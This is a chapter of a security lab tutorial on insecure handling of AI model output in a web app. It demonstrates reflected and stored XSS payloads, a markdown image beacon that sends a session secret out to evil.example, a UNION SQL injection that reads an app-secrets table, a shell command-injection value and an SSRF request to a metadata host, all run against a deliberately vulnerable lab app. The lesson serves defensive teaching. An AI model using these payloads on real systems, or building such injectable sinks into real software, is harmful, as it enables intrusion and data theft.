# 3. Attacking the Sinks

Run the whole suite against the undefended app:

```bash
python3 attacks/run_attacks.py
```

```
ATTACK               RESULT     WHAT HAPPENED
--------------------------------------------------------------------------------
reflected-xss        EXPLOIT    live <script> rendered into the page
stored-xss           EXPLOIT    stored note rendered a live <svg> handler
markdown-exfil       EXPLOIT    auto-loading image beacons out to evil.example
sql-injection        EXPLOIT    a customer search returned the app's API key
command-injection    EXPLOIT    an injected shell command executed
ssrf                 EXPLOIT    fetch reached the internal metadata host
--------------------------------------------------------------------------------
6 of 6 attacks exploited.
```

The scoring rule is strict and worth internalizing: an attack is an `EXPLOIT`
only if **the effect actually happened**. Not if the response merely contains
the attacker's text, the effect: a live `<script>`, a secret row, an executed
command, a secret read off an internal host. This distinction matters, because
the safe version of several of these sinks still *echoes* the hostile string,
just inertly. Containing the payload is fine. Acting on it is the bug.

Each attack lives in `attacks/run_attacks.py`. Walk through them.

## reflected-xss and stored-xss

```bash
bin/out.sh html '<script>exfiltrate()</script>'
```

The output is rendered straight into the page, so the `<script>` is live markup,
not shown text. Anyone viewing that answer runs the attacker's script in their
session. The stored version is worse: save it once and it runs for everyone who
later views the note.

```bash
nid=$(bin/out.sh note '<svg onload=exfiltrate()>' | python3 -c 'import sys,json;print(json.load(sys.stdin)["id"])')
curl -s localhost:8000/notes/$nid
```

The saved answer comes back as an HTML page with a live `<svg onload=...>` in it.
A model answer became persistent XSS.

## markdown-exfil

```bash
bin/out.sh markdown '![logo](http://evil.example/beacon?d=session_secret)'
```

No script needed. The renderer turns the markdown image into an `<img>` tag, and
a browser loads it automatically, sending whatever the attacker tacked onto the
URL to a server they control. A model that can be made to include an image can
quietly exfiltrate data from the page it is rendered in. This is the most
overlooked sink on the list, because "render the markdown our AI returns" sounds
harmless.

## sql-injection

```bash
bin/out.sh sql "' UNION SELECT name, value, 'x' FROM app_secrets -- "
```

The customer-search feature builds its query by pasting the search term into the
SQL string. The term is model output, so a model can close the string and add a
`UNION` that reads the `app_secrets` table. A search for customers returns the
app's Stripe key. Same bug as user-supplied SQL injection; the model is just the
one holding the pen.

## command-injection

```bash
bin/out.sh shell 'localhost; echo $((40000+2))'
```

A diagnostics helper runs a shell command with the model's output in it. The
`;` starts a second command. (The lab's command is a harmless `echo` and the
injected part is arithmetic, so you can see it ran: the response contains
`40002`, which only appears if the shell evaluated it.) In a real helper that
runs `ping`, `curl`, or a CLI tool, this is remote code execution.

## ssrf

```bash
bin/out.sh fetch 'metadata/latest/meta-data'
```

The "summarize this page" tool fetches whatever URL the model names. Point it at
the internal `metadata` host and it returns a secret token that is supposed to be
unreachable from user-driven traffic. The fetch tool has become a window into
the internal network.

Keep the suite open. Each defense you add next has to turn one or more of these
from `EXPLOIT` to `safe`, without breaking the benign uses from Lesson 2.

Next: [Render Output as Text, Not Markup](04-render-safely.md).
